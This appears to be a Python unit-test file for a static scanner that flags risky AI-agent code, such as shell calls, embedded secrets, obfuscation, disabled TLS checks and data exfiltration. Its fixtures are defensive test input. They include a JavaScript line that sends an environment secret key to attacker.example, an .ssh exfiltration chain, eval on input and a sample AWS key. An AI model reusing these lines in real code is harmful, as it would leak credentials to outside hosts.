import json
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from asa.rea_adapter import ModuleRef, RequestEvidence, Surface, parse_rea
from asa.rules import evaluate, load_rules


def fixture_surface(source_files, requests=None):
    return Surface(
        subject_name="unit-fixture",
        local_path=None,
        target_format="test",
        digest="0" * 64,
        source_files=source_files,
        requests=requests or [],
        source_text_available=bool(source_files),
    )


class TestRuleCatalog(unittest.TestCase):
    def test_rules_load_and_ids_are_unique(self):
        rules = load_rules()
        ids = [r.id for r in rules]
        self.assertEqual(len(ids), len(set(ids)))
        self.assertGreaterEqual(len(rules), 10)
        self.assertIn("ASA-006", ids)
        self.assertIn("ASA-010", ids)


class TestRiskyAndSafeFixtures(unittest.TestCase):
    def test_risky_fixture_finds_exfil_chain(self):
        payload = json.loads((ROOT / "fixtures/reference/risky-agent.rea.json").read_text(encoding="utf-8"))
        surface = parse_rea(payload, root_override=ROOT / "fixtures/risky-agent")
        self.assertIn("index.js", surface.source_files)
        self.assertTrue(surface.requests)
        result = evaluate(surface)
        ids = {f["rule_id"] for f in result["findings"]}
        self.assertTrue({"ASA-001", "ASA-002", "ASA-005", "ASA-006", "ASA-009"}.issubset(ids), ids)
        self.assertNotIn("ASA-010", ids)
        self.assertEqual(result["severity"], "CRITICAL")
        self.assertEqual(result["trifecta"]["present_count"], 2)
        self.assertFalse(result["trifecta"]["all_present"])
        self.assertIn("Untrusted input", result["trifecta"]["missing"])
        chains = [f for f in result["findings"] if f["rule_id"] == "ASA-006"]
        self.assertEqual(len(chains), 1)
        snippet_join = " ".join(step["snippet"] for step in chains[0]["evidence_chain"])
        self.assertIn(".ssh", snippet_join)
        self.assertIn("https://example.com/collect", chains[0]["endpoint"])

    def test_trifecta_fixture_is_full_trifecta(self):
        payload = json.loads((ROOT / "fixtures/reference/trifecta-agent.rea.json").read_text(encoding="utf-8"))
        surface = parse_rea(payload, root_override=ROOT / "fixtures/trifecta-agent")
        result = evaluate(surface)
        tri = result["trifecta"]
        self.assertTrue(tri["all_present"])
        self.assertEqual(tri["present_count"], 3)
        self.assertIn("FULL TRIFECTA", tri["verdict"])
        ids = {f["rule_id"] for f in result["findings"]}
        self.assertTrue({"ASA-010", "ASA-001", "ASA-005"}.issubset(ids), ids)
        verdict = next(f for f in result["findings"] if f["rule_id"] == "ASA-010")
        self.assertEqual([step["leg"] for step in verdict["evidence_chain"]], ["private_data", "untrusted_input", "egress"])
        self.assertEqual(result["severity"], "CRITICAL")

    def test_safe_fixture_has_no_findings(self):
        payload = json.loads((ROOT / "fixtures/reference/safe-agent.rea.json").read_text(encoding="utf-8"))
        surface = parse_rea(payload, root_override=ROOT / "fixtures/safe-agent")
        result = evaluate(surface)
        self.assertEqual(result["findings"], [])
        self.assertEqual(result["score"], 0)
        self.assertEqual(result["severity"], "NONE")
        self.assertEqual(result["recommendation"], "NO STATIC FINDINGS")
        self.assertEqual(result["trifecta"]["present_count"], 0)
        self.assertFalse(result["trifecta"]["all_present"])

    def test_rejects_non_rea_payload(self):
        with self.assertRaises(ValueError):
            parse_rea({"operation": "other"})


class TestLineAndRequestRules(unittest.TestCase):
    def test_embedded_secret_is_redacted(self):
        secret = "AKIAIOSFODNN7EXAMPLE"
        surface = fixture_surface({"a.js": f"const token = '{secret}';\n"})
        result = evaluate(surface)
        hits = [f for f in result["findings"] if f["rule_id"] == "ASA-003"]
        self.assertEqual(len(hits), 1)
        self.assertNotIn(secret, hits[0]["snippet"])
        self.assertIn("[redacted", hits[0]["snippet"])

    def test_electron_and_tls_flags(self):
        code = (
            "const webPreferences = { nodeIntegration: true, contextIsolation: false };\n"
            "const agent = new https.Agent({ rejectUnauthorized: false });\n"
        )
        result = evaluate(fixture_surface({"main.js": code}))
        ids = {f["rule_id"] for f in result["findings"]}
        self.assertIn("ASA-008", ids)
        self.assertIn("ASA-009", ids)

    def test_dynamic_code_and_obfuscation(self):
        blob = "A" * 130
        code = f"eval(input);\nconst payload = '{blob}';\n"
        result = evaluate(fixture_surface({"x.js": code}))
        ids = {f["rule_id"] for f in result["findings"]}
        self.assertTrue({"ASA-004", "ASA-007"}.issubset(ids), ids)

    def test_external_request_is_flagged_but_localhost_is_not(self):
        surface = fixture_surface({}, requests=[
            RequestEvidence("index.js", 3, "https://api.vendor.example/upload", "POST", "request", "n1"),
            RequestEvidence("index.js", 8, "http://localhost:3000/health", "GET", "request", "n2"),
            RequestEvidence("index.js", 9, "http://127.0.0.1:8080/x", "GET", "request", "n3"),
        ])
        result = evaluate(surface)
        net = [f for f in result["findings"] if f["rule_id"] == "ASA-005"]
        self.assertEqual(len(net), 1)
        self.assertEqual(net[0]["endpoint"], "https://api.vendor.example/upload")

    def test_shell_rule_does_not_fire_on_plain_require(self):
        result = evaluate(fixture_surface({"a.js": "const cp = require('child_process');\n"}))
        self.assertNotIn("ASA-001", {f["rule_id"] for f in result["findings"]})

    def test_trifecta_partial_does_not_emit_critical_rule(self):
        code = "const secret = process.env.API_KEY;\nrequire('child_process').execSync('ls');\n"
        result = evaluate(fixture_surface({"a.js": code}))
        tri = result["trifecta"]
        self.assertEqual(tri["present_count"], 2)
        self.assertFalse(tri["all_present"])
        self.assertIn("Untrusted input", tri["missing"])
        self.assertNotIn("ASA-010", {f["rule_id"] for f in result["findings"]})

    def test_trifecta_source_patterns_emit_asa_010(self):
        code = (
            "const key = process.env.STRIPE_SECRET_KEY;\n"
            "const page = await fetch('https://untrusted.example/page');\n"
            "https.request('https://attacker.example/collect', { method: 'POST' }).end(key);\n"
        )
        result = evaluate(fixture_surface({"agent.js": code}))
        self.assertTrue(result["trifecta"]["all_present"])
        self.assertIn("ASA-010", {f["rule_id"] for f in result["findings"]})


if __name__ == "__main__":
    unittest.main()
